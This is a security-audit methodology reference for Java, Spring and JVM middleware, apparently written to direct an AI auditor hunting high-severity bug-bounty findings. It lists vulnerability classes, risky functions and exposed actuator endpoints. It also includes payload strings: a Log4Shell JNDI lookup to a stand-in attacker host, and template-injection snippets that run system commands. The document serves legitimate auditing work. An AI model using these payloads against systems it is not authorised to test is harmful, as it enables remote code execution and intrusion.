# Java Platform Reference

> Methodology for auditing Java/JVM applications, Spring, enterprise middleware, and Java-based infrastructure.


> **CRITICAL MANDATE: ZERO AI SLOP**
> Do not report generic SAST findings, theoretical missing checks, or low-impact issues (e.g., ReDoS, DoS, resource exhaustion, missing headers, theoretical CSRF). Denial of Service findings are categorically out of scope. Only use this methodology to hunt for **1 solid, unconditionally exploitable, bug-bounty rewardable High/Critical vulnerability**.

---

## Target Profile

- Spring Boot / Spring Framework applications
- Java EE / Jakarta EE enterprise applications
- Apache middleware (Struts, Tomcat, Kafka, Camel)
- Build tools (Maven, Gradle plugins)
- Android applications (partial overlap)
- Scala/Kotlin JVM applications

---

## Primary Vulnerability Classes

### 1. Insecure Deserialization

**Critical attack surface in Java.** Most impactful vulnerability class.

**Dangerous deserializers:**
- `ObjectInputStream.readObject()` — classic Java deserialization
- `XMLDecoder` — XML-based object instantiation
- `XStream` — XML/JSON serialization with type instantiation
- `SnakeYAML.load()` — YAML with arbitrary type construction
- `Fastjson` — autoType feature enables RCE
- `Jackson` with `enableDefaultTyping()` or `@JsonTypeInfo` polymorphic
- `Hessian` / `Burlap` — binary serialization
- `Kryo` without class registration

**Gadget libraries:** Commons Collections, Commons Beanutils, Spring, ROME, C3P0, Hibernate, Vaadin — any of these on classpath + unsafe deserialization = RCE

**Audit:** Find all deserialization entry points. Check if untrusted data reaches them. Check classpath for gadget libraries.

### 2. Expression Language Injection

- **SpEL** (Spring Expression Language): `SpelExpressionParser.parseExpression(userInput)`
- **OGNL** (Struts): `OgnlUtil.getValue(userInput, context)`
- **MVEL**: `MVEL.eval(userInput)`
- **EL** (JSP/JSF): `${userInput}` in templates
- **JEXL**: `JexlEngine.createExpression(userInput)`

Any of these with user-controlled input → RCE.

### 3. JNDI Injection (Log4Shell pattern)

- `InitialContext.lookup(userInput)` — classic JNDI injection
- Log4j2 message format: `${jndi:ldap://attacker/exploit}`
- JNDI references in: LDAP, RMI, DNS, CORBA
- Spring property resolution with JNDI
- JMX MBean registration with user-controlled names

### 4. Server-Side Template Injection

- Thymeleaf: `__${userInput}__` preprocessor expressions
- FreeMarker: `<#assign ex="freemarker.template.utility.Execute"?new()>`
- Velocity: `#set($x=$rt.exec("cmd"))`
- JSP EL: `${Runtime.getRuntime().exec("cmd")}`
- Pebble: SSTI via `{% set cmd = 'id' %}`

### 5. XXE (XML External Entities)

- `DocumentBuilderFactory` without feature hardening
- `SAXParserFactory` without disabling external entities
- `XMLReader` without secure processing
- `Unmarshaller` (JAXB) with external entities
- SOAP/XML-RPC endpoints parsing untrusted XML

### 6. SQL Injection

- JDBC with string concatenation
- HQL/JPQL injection via concatenation
- MyBatis `${param}` (string substitution) vs `#{param}` (parameterized)
- JPA Criteria API misuse with user input in predicates

---

## Spring-Specific Audit Points

### Spring Boot Actuators
- `/actuator/env` — environment variables, secrets
- `/actuator/heapdump` — heap dump containing credentials
- `/actuator/jolokia` → JNDI injection / RCE
- `/actuator/gateway/routes` — route manipulation (Spring Cloud Gateway)
- Check: Are actuators exposed without authentication?

### Spring Security
- Filter chain ordering (authentication before authorization?)
- `permitAll()` patterns (too broad?)
- Method-level security (`@PreAuthorize`, `@Secured`) consistency
- CSRF protection disabled for state-changing operations?
- Remember-me token security

### Spring Data
- SpEL in `@Query` annotations with user input
- Dynamic query generation with concatenation
- Method name derivation with injection potential

### Spring Cloud
- Config server: path traversal in property source lookup
- Gateway: route predicate injection, filter abuse
- Eureka: service registration spoofing

---

## Servlet Container Audit Points

- Default servlet serving sensitive files (.xml, .properties, .class)
- Path normalization between servlet container and application
- Session management: predictable session IDs, session fixation
- JSP compilation with user-controlled content

---

## Key Functions to Audit

| Function | Risk |
|---|---|
| `ObjectInputStream.readObject()` | Deserialization RCE |
| `XMLDecoder.readObject()` | XML deserialization RCE |
| `SpelExpressionParser.parseExpression()` | SpEL injection |
| `Runtime.exec()` / `ProcessBuilder` | Command injection |
| `InitialContext.lookup()` | JNDI injection |
| `DocumentBuilderFactory.newInstance()` | XXE (if not hardened) |
| `Statement.execute()` with string concat | SQL injection |
| `URL.openStream()` / `HttpURLConnection` | SSRF |
| `Class.forName()` + `newInstance()` | Dynamic class loading |

---

## Key Questions

1. Is any form of Java deserialization used with untrusted input?
2. Are expression languages (SpEL, OGNL, EL) evaluating user input?
3. Are Spring Boot actuators exposed and authenticated?
4. Is XML parsing hardened against XXE?
5. Are there JNDI lookups with user-influenced input?
6. What gadget libraries are on the classpath?
